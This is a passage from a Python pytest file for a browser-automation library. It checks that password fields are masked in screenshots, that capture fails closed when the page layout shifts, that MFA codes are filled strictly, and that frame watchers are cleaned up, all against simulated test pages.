        with pytest.raises(Error, match="layout changed during screenshot capture"):
            _ = await mask.capture(page, _take_after_rerender)

        retried_rerender_shot = await mask.capture(page, lambda locators: page.screenshot(mask=locators, type="png"))
        assert _count_color(retried_rerender_shot, (0, 255, 0)) == 0

        # 5. If an unmasked main frame gains a secret input during capture, capture fails closed so callers retry.
        _ = await page.goto(origin_late, wait_until="load")

        async def _take_with_late_secret(locators: list[Locator]) -> bytes:
            await page.evaluate(
                """(secret) => {
                    const late = document.createElement('input');
                    late.type = 'password';
                    late.value = secret;
                    document.getElementById('late-host').appendChild(late);
                }""",
                SECRET_PASSWORD,
            )
            return await page.screenshot(mask=locators, type="png")

        with pytest.raises(Error, match="layout changed during screenshot capture"):
            _ = await mask.capture(page, _take_with_late_secret)


@pytest.mark.asyncio
async def test_screenshot_mask_scrollbars_tab_binding_lossless_jpeg_firefox_and_malformed_rows() -> None:
    """R20-R21: Classic scrollbars, mobile emulation, tab-switch binding, production JPEG path, Firefox utility read, strict parser."""
    from io import BytesIO

    from notte_browser.vault import _parse_input_readings, _read_frame_inputs
    from PIL import Image

    # 1. Strict parser rejects malformed rows (bare string, short tuple, NaN, inf, bool, negative dims), accepts zero-area.
    assert _parse_input_readings([["ok", 10, 20, 0, 0]]) == [("ok", None)]
    for bad in (
        ["bare-string"],
        [["only-value"]],
        [["secret", float("nan"), 0, 10, 10]],
        [["secret", 0, float("inf"), 10, 10]],
        [["secret", True, 0, 10, 10]],
        [["secret", 0, 0, -1, 10]],
    ):
        with pytest.raises(Error):
            _ = _parse_input_readings(bad)

    # 2. Stock Playwright Firefox frame skips both CDP and main-world evaluate_all, using trusted utility-world handles.
    class _FirefoxBrowserType:
        name = "firefox"

    class _FirefoxBrowser:
        browser_type = _FirefoxBrowserType()

    class _FirefoxContext:
        browser = _FirefoxBrowser()

        async def new_cdp_session(self, _target: Frame | Page) -> None:
            raise AssertionError("Firefox must not call new_cdp_session")

    class _FirefoxPage:
        context = _FirefoxContext()

    class _FirefoxHandle:
        disposed = False

        async def input_value(self) -> str:
            return SECRET_PASSWORD

        async def bounding_box(self) -> dict[str, float]:
            return {"x": 10.0, "y": 20.0, "width": 100.0, "height": 30.0}

        async def dispose(self) -> None:
            self.disposed = True

    ff_handle = _FirefoxHandle()

    class _FirefoxLocator:
        async def evaluate_all(self, *_args: str) -> list[list[str | int | float]]:
            raise AssertionError("Firefox must not call main-world evaluate_all")

        async def element_handles(self) -> list[_FirefoxHandle]:
            return [ff_handle]

    _FirefoxFrame = type(
        "_FirefoxFrame",
        (),
        {
            "__module__": "playwright.async_api._generated",
            "parent_frame": None,
            "page": _FirefoxPage(),
            "locator": lambda _self, _sel: _FirefoxLocator(),
        },
    )
    ff_readings, ff_vp, ff_amb = await _read_frame_inputs(_FirefoxFrame())  # pyright: ignore[reportArgumentType]
    assert ff_readings == [(SECRET_PASSWORD, (10.0, 20.0, 100.0, 30.0))]
    assert ff_vp is None and ff_amb is False and ff_handle.disposed is True

    # 3. Classic scrollbars with no_viewport=True AND mobile emulation without viewport meta keep exact mask alignment.
    origin_sb = "https://victim.example.com/scrollbars"
    origin_mobile = "https://victim.example.com/mobile"
    origin_tab_b = "https://victim.example.com/tab-b"

    def _sb_html(secret_bg: str) -> str:
        return f"""<style>
            ::-webkit-scrollbar {{ width: 20px; height: 20px; }}
            ::-webkit-scrollbar-track {{ background: #eeeeee; }}
            ::-webkit-scrollbar-thumb {{ background: #888888; }}
            html {{ overflow: scroll; scrollbar-gutter: stable; }}
            body {{ margin: 0; width: 2000px; height: 2000px; background: #ffffff; }}
        </style>
        <input id="pw" type="password" value="{SECRET_PASSWORD}"
            style="position:fixed;right:25px;bottom:25px;width:160px;height:32px;background:{secret_bg};color:{secret_bg};border:0;" />"""

    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_sb: _sb_html("#00ff00"),
        origin_mobile: f"""<body style="margin:0;background:#ffffff;">
            <input id="mob-pw" type="password" value="{SECRET_PASSWORD}"
                style="margin:20px;width:200px;height:40px;background:#00ff00;color:#00ff00;border:0;" />
        </body>""",
        origin_tab_b: '<body style="margin:0;background:#ff0000;"><input id="tab-b-secret" value="tab-b" /></body>',
    }
    leaks: list[str] = []
    vault = _make_vault(origin_sb)
    _ = await vault.get_credentials_async(origin_sb)
    mask = VaultSecretsScreenshotMask(vault=vault)

    async with stock_async_playwright() as p:
        browser = await p.chromium.launch(channel="chromium", headless=True)
        try:
            # 3a. Classic scrollbars with no_viewport=True
            page = await browser.new_page(no_viewport=True)
            await page.route("**/*", lambda route: _serve_pages(pages, leaks, route))  # pyright: ignore[reportArgumentType]
            _ = await page.goto(origin_sb, wait_until="load")

            png_sb = await mask.capture(
                page,  # pyright: ignore[reportArgumentType]
                lambda locators: page.screenshot(mask=locators, type="png"),
            )
            with Image.open(BytesIO(png_sb)) as img_sb:
                rgb_sb = img_sb.convert("RGB")
                colors_sb = dict((px, c) for c, px in (rgb_sb.getcolors(maxcolors=rgb_sb.width * rgb_sb.height) or []))
            assert colors_sb.get((0, 255, 0), 0) == 0
            assert colors_sb.get((255, 0, 255), 0) > 4000
            await page.close()

            # 3b. Mobile emulation without viewport meta tag (layout viewport 980px > configured 390px)
            mob_page = await browser.new_page(
                viewport={"width": 390, "height": 844}, is_mobile=True, device_scale_factor=2
            )
            await mob_page.route("**/*", lambda route: _serve_pages(pages, leaks, route))  # pyright: ignore[reportArgumentType]
            _ = await mob_page.goto(origin_mobile, wait_until="load")
            png_mob = await mask.capture(
                mob_page,  # pyright: ignore[reportArgumentType]
                lambda locators: mob_page.screenshot(mask=locators, type="png"),
            )
            with Image.open(BytesIO(png_mob)) as img_mob:
                rgb_mob = img_mob.convert("RGB")
                colors_mob = dict(
                    (px, c) for c, px in (rgb_mob.getcolors(maxcolors=rgb_mob.width * rgb_mob.height) or [])
                )
            assert colors_mob.get((0, 255, 0), 0) == 0
            assert colors_mob.get((255, 0, 255), 0) > 4000
            await mob_page.close()
        finally:
            await browser.close()

    # 4. Production BrowserWindow.screenshot() path: lossless PNG -> mask -> JPEG produces byte-for-byte identical
    #    output when interior secret pixels change, AND stays bound to Tab A even if self._page switches to Tab B.
    async with NotteSession(headless=True, vault=vault) as session:
        page_a = session.window.page
        await page_a.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await page_a.goto(origin_sb, wait_until="load")

        prod_shot_1 = await session.window.screenshot()
        await page_a.evaluate(
            "() => { const el = document.getElementById('pw'); el.style.background = '#00ffff'; el.style.color = '#00ffff'; }"
        )
        prod_shot_2 = await session.window.screenshot()
        assert prod_shot_1 == prod_shot_2

        page_b = await page_a.context.new_page()
        await page_b.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await page_b.goto(origin_tab_b, wait_until="load")

        orig_scan = mask._scan_secret_boxes  # pyright: ignore[reportPrivateUsage]
        switched = False

        async def _switch_tab_on_first_scan(
            target_page: Page,
            hidden: set[str],
            *,
            start_watches: bool = False,
            active_watches: dict[Frame, vault_module._FrameWatchHandle] | None = None,  # pyright: ignore[reportPrivateUsage]
        ) -> tuple[
            list[vault_module._MaskBox],  # pyright: ignore[reportPrivateUsage]
            set[Frame],
            vault_module._ViewportMetrics | None,  # pyright: ignore[reportPrivateUsage]
            bool,
        ]:
            nonlocal switched
            res = await orig_scan(target_page, hidden, start_watches=start_watches, active_watches=active_watches)
            if not switched:
                switched = True
                session.window._page = page_b  # pyright: ignore[reportPrivateUsage]
            return res

        mask._scan_secret_boxes = _switch_tab_on_first_scan  # pyright: ignore[reportPrivateUsage, reportAttributeAccessIssue]
        session.window.screenshot_mask = mask
        try:
            shot = await session.window.screenshot()
            with Image.open(BytesIO(shot)) as img_s:
                rgb_s = img_s.convert("RGB")
                # Tab B has a solid red (#ff0000) body; Tab A has white body + magenta mask.
                red_pixels = sum(
                    c
                    for c, (r, g, b) in (rgb_s.getcolors(maxcolors=rgb_s.width * rgb_s.height) or [])
                    if r > 220 and g < 35 and b < 35
                )
                magenta_pixels = sum(
                    c
                    for c, (r, g, b) in (rgb_s.getcolors(maxcolors=rgb_s.width * rgb_s.height) or [])
                    if r > 220 and g < 35 and b > 220
                )
            assert red_pixels == 0
            assert magenta_pixels > 4000
        finally:
            session.window._page = page_a  # pyright: ignore[reportPrivateUsage]
            await page_b.close()


@pytest.mark.asyncio
async def test_transient_screenshot_time_layout_change_fails_closed_and_caret_initial_avoids_it() -> None:
    """Diffrey R3 #1: Temporary screenshot-time layout shifts fail closed, and production uses caret='initial'."""
    from io import BytesIO

    from PIL import Image

    origin_a = "https://victim.example.com/transient-layout"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f"""<style>
            body {{ margin: 0; background: #ffffff; }}
            #pw {{
                position: fixed;
                left: 20px;
                top: 20px;
                width: 180px;
                height: 36px;
                background: #00ff00;
                color: #00ff00;
                border: 0;
            }}
            /* Simulates a page rule triggered by Playwright's temporary caret='hide' inline style mutation. */
            input[style] {{ transform: translateY(150px); }}
        </style>
        <body>
            <input id="pw" type="password" value="{SECRET_PASSWORD}" />
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)
    _ = await vault.get_credentials_async(origin_a)
    mask = VaultSecretsScreenshotMask(vault=vault)

    async with NotteSession(headless=True, vault=vault) as session:
        page = session.window.page
        await page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await page.goto(origin_a, wait_until="load")

        # 1. Production BrowserWindow.screenshot() passes caret='initial', so Playwright never mutates `style`
        #    and #pw stays stationary and fully masked (zero green pixels).
        prod_shot = await session.window.screenshot()
        with Image.open(BytesIO(prod_shot)) as img_prod:
            rgb_prod = img_prod.convert("RGB")
            green_px = sum(
                c
                for c, (r, g, b) in (rgb_prod.getcolors(maxcolors=rgb_prod.width * rgb_prod.height) or [])
                if g > 200 and r < 50 and b < 50
            )
            magenta_px = sum(
                c
                for c, (r, g, b) in (rgb_prod.getcolors(maxcolors=rgb_prod.width * rgb_prod.height) or [])
                if r > 220 and g < 35 and b > 220
            )
        assert green_px == 0
        assert magenta_px > 4000

        # 2. If a caller uses default caret='hide' (which injects and removes `style`, transiently shifting #pw),
        #    the isolated-world layout watcher catches the transient displacement and fails closed.
        with pytest.raises(Error, match="layout changed during screenshot capture"):
            _ = await mask.capture(page, lambda locators: page.screenshot(mask=locators, type="png"))

        # 3. A temporary move-and-move-back during capture (restored before post-scan) is also caught and fails closed.
        async def _take_with_temporary_move(locators: list[Locator]) -> bytes:
            await page.evaluate("() => { document.getElementById('pw').classList.add('moved'); }")
            await page.add_style_tag(content=".moved { top: 260px !important; }")
            await page.evaluate("() => new Promise(r => requestAnimationFrame(() => requestAnimationFrame(r)))")
            raw = await page.screenshot(mask=locators, type="png", caret="initial")
            await page.evaluate("() => { document.getElementById('pw').classList.remove('moved'); }")
            return raw

        with pytest.raises(Error, match="layout changed during screenshot capture"):
            _ = await mask.capture(page, _take_with_temporary_move)

    # 4. Unnamed same-URL sibling iframes on stock Chromium must not collide on watch tokens and must succeed cleanly.
    origin_siblings = "https://victim.example.com/same-url-siblings"
    pages_sib: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_siblings: f"""<body style="margin:0;background:#ffffff;">
            <iframe srcdoc='<input type="password" value="{SECRET_PASSWORD}" style="width:120px;height:30px;background:#00ff00;border:0;" />' width="200" height="80"></iframe>
            <iframe srcdoc='<input type="text" value="public" />' width="200" height="80"></iframe>
        </body>""",
    }
    async with stock_async_playwright() as p:
        browser = await p.chromium.launch(channel="chromium", headless=True)
        try:
            sib_page = await browser.new_page()
            await sib_page.route("**/*", lambda route: _serve_pages(pages_sib, leaks, route))  # pyright: ignore[reportArgumentType]
            _ = await sib_page.goto(origin_siblings, wait_until="load")
            sib_shot = await mask.capture(
                sib_page,  # pyright: ignore[reportArgumentType]
                lambda locators: sib_page.screenshot(mask=locators, type="png", caret="initial"),
            )
            with Image.open(BytesIO(sib_shot)) as img_sib:
                rgb_sib = img_sib.convert("RGB")
                colors_sib = dict(
                    (px, c) for c, px in (rgb_sib.getcolors(maxcolors=rgb_sib.width * rgb_sib.height) or [])
                )
            assert colors_sib.get((0, 255, 0), 0) == 0
            assert colors_sib.get((255, 0, 255), 0) > 4000
        finally:
            await browser.close()


@pytest.mark.asyncio
async def test_prefilled_clear_before_keydown_and_strict_mfa_digits(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verified char fill clears prefilled values before first keydown; MFA rejects extra single-box or split-box digits."""
    from pyotp.totp import TOTP

    monkeypatch.setattr(TOTP, "now", lambda _self: "123456")

    origin_a = "https://app.example.com/clear-and-mfa"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <input id="prefilled-otp" type="text" value="999999" />
            <input id="prefixed-otp" type="text" />
            <input id="formatted-otp" type="text" />
            <div id="split-extra-otp">
                <input id="se-0" type="text" />
                <input id="se-1" type="text" />
                <input id="se-2" type="text" />
                <input id="se-3" type="text" />
                <input id="se-4" type="text" />
                <input id="se-5" type="text" />
            </div>
            <script>
                const prefilled = document.getElementById("prefilled-otp");
                prefilled.addEventListener("keydown", (event) => {
                    if (prefilled.value.length >= 6) {
                        event.preventDefault();
                    }
                });
                const prefixed = document.getElementById("prefixed-otp");
                let addedPrefix = false;
                prefixed.addEventListener("input", () => {
                    if (!addedPrefix && prefixed.value.length === 6) {
                        addedPrefix = true;
                        prefixed.value = "9" + prefixed.value;
                    }
                });
                const formatted = document.getElementById("formatted-otp");
                formatted.addEventListener("input", () => {
                    const digits = formatted.value.replace(/[^0-9]/g, "");
                    formatted.value = digits.length > 3 ? digits.slice(0, 3) + "-" + digits.slice(3) : digits;
                });
                const seBoxes = [...document.querySelectorAll("#split-extra-otp input")];
                seBoxes.forEach((box, idx) => {
                    box.addEventListener("input", () => {
                        if (idx === 0) {
                            // Contaminate the next box before focus arrives on digit 2.
                            seBoxes[1].value = "9";
                        }
                        if (idx + 1 < seBoxes.length) {
                            seBoxes[idx + 1].focus();
                        }
                    });
                });
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        page = session.window.page
        await page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await page.goto(origin_a, wait_until="load")

        # 1. Prefilled max-length keydown guard passes when clear_before_fill=True clears before keydown.
        cleared_ok = await session.aexecute(
            MultiFactorFillAction(selector="#prefilled-otp", value=MFA, clear_before_fill=True),
            raise_on_failure=True,
        )
        assert cleared_ok.success
        assert await page.locator("#prefilled-otp").input_value() == "123456"

        # 2. Extra prefix digit retained in single-box OTP field must be rejected.
        prefixed_res = await session.aexecute(
            MultiFactorFillAction(selector="#prefixed-otp", value=MFA),
            raise_on_failure=False,
        )
        assert prefixed_res.success is False
        assert isinstance(prefixed_res.exception, TextNotKeptError)

        # 3. Extra digit injected into a later split OTP box between keystrokes must be rejected.
        split_extra_res = await session.aexecute(
            MultiFactorFillAction(selector="#se-0", value=MFA),
            raise_on_failure=False,
        )
        assert split_extra_res.success is False
        assert isinstance(split_extra_res.exception, TextNotKeptError)

        # 4. Formatted OTP with separator hyphen still succeeds with exact digits.
        formatted_ok = await session.aexecute(
            MultiFactorFillAction(selector="#formatted-otp", value=MFA),
            raise_on_failure=True,
        )
        assert formatted_ok.success
        assert await page.locator("#formatted-otp").input_value() == "123-456"


@pytest.mark.asyncio
async def test_finish_verified_typing_timeout_raises_instead_of_succeeding(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A stalled completion event check raises ActionExecutionError rather than succeeding silently."""
    import notte_browser.execution as exec_mod

    origin_a = "https://app.example.com/finish-timeout"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: '<body><input id="email" type="email" /></body>',
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async def _stalled_touch(_page: Page) -> bool:
        never: asyncio.Future[bool] = asyncio.get_running_loop().create_future()
        return await never

    monkeypatch.setattr(exec_mod, "_VERIFIED_READBACK_TIMEOUT_S", 0.5)
    monkeypatch.setattr(exec_mod, "is_touch_page", _stalled_touch)

    async with NotteSession(headless=True, vault=vault) as session:
        page = session.window.page
        await page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await page.goto(origin_a, wait_until="load")

        res = await session.aexecute(FillAction(selector="#email", value=EMAIL), raise_on_failure=False)
        assert res.success is False
        assert isinstance(res.exception, ActionExecutionError)
        assert "Timed out finishing typing" in str(res.exception)


@pytest.mark.asyncio
async def test_patchright_watch_setup_cancellation_cleans_up_watchers() -> None:
    """Diffrey R4 #1: Cancellation after Patchright installs a watcher still stops and deletes it."""
    if config.browser_backend != BrowserBackend.PATCHRIGHT:
        pytest.skip("Patchright-only watch cancellation test")

    origin_a = "https://victim.example.com/cancel-watch"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f'<body><input id="pw" type="password" value="{SECRET_PASSWORD}" /></body>',
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)
    _ = await vault.get_credentials_async(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        page = session.window.page
        await page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await page.goto(origin_a, wait_until="load")
        frame = page.main_frame

        orig_evaluate = frame.evaluate
        installed = asyncio.Event()
        release = asyncio.Event()
        first_call = True

        async def _eval_cancel_after_install(
            expression: str,
        ) -> vault_module._JsonValue:  # pyright: ignore[reportPrivateUsage]
            nonlocal first_call
            res = await orig_evaluate(expression)
            if first_call and "__notteMaskWatches" in expression:
                first_call = False
                installed.set()
                await release.wait()
            return res

        frame.evaluate = _eval_cancel_after_install  # type: ignore[method-assign]
        task = asyncio.create_task(
            vault_module._start_frame_watch(frame)  # pyright: ignore[reportPrivateUsage]
        )
        try:
            installed_wait = asyncio.create_task(installed.wait())
            done, pending = await asyncio.wait({task, installed_wait}, timeout=5.0, return_when=asyncio.FIRST_COMPLETED)
            if installed_wait in pending:
                _ = installed_wait.cancel()
                with pytest.raises(asyncio.CancelledError):
                    _ = await installed_wait
            if task in done:
                _ = await task
                pytest.fail("Patchright watch setup finished before pausing for cancellation")
            assert installed.is_set(), "Timed out waiting for Patchright watcher installation"
            # Watcher is now installed in the browser, while _start_frame_watch is still awaiting frame.evaluate.
            assert await orig_evaluate("() => Object.keys(globalThis.__notteMaskWatches || {}).length") == 1
            _ = task.cancel()
            with pytest.raises(asyncio.CancelledError):
                _ = await task
            assert await orig_evaluate("() => Object.keys(globalThis.__notteMaskWatches || {}).length") == 0
        finally:
            release.set()
            if not task.done():
                _ = task.cancel()
                try:
                    _ = await task
                except asyncio.CancelledError:
                    pass
            frame.evaluate = orig_evaluate  # type: ignore[method-assign]


@pytest.mark.asyncio
async def test_cdp_watch_close_detaches_session_after_stop_timeout() -> None:
    """Diffrey R5: A CDP watch whose stop request exceeds its cleanup deadline still detaches its CDP session."""
    async with stock_async_playwright() as p:
        browser = await p.chromium.launch(channel="chromium", headless=True)
        try:
            page = await browser.new_page()
            await page.set_content(f'<input id="pw" type="password" value="{SECRET_PASSWORD}" />')
            _readings, _vp, watch = await vault_module._start_frame_watch(  # pyright: ignore[reportPrivateUsage]
                page.main_frame  # pyright: ignore[reportArgumentType]
            )
            assert watch is not None
            assert watch.cdp is not None
            cdp = watch.cdp

            stall = asyncio.Event()
            stop_attempted = False
            detach_completed = False
            orig_send = cdp.send
            orig_detach = cdp.detach

            async def _stalled_send(
                method: str,
                params: dict[str, vault_module._JsonValue] | None = None,  # pyright: ignore[reportPrivateUsage]
            ) -> dict[str, vault_module._JsonValue]:  # pyright: ignore[reportPrivateUsage]
                nonlocal stop_attempted
                if method == "Runtime.evaluate":
                    stop_attempted = True
                    await stall.wait()
                return await orig_send(method, params)  # pyright: ignore[reportArgumentType]

            async def _tracked_detach() -> None:
                nonlocal detach_completed
                await orig_detach()
                detach_completed = True

            cdp.send = _stalled_send  # type: ignore[method-assign]
            cdp.detach = _tracked_detach  # type: ignore[method-assign]
            try:
                await watch.close(timeout_s=0.05)
                assert stop_attempted is True
                assert detach_completed is True
                assert watch.cdp is None
            finally:
                stall.set()
        finally:
            await browser.close()
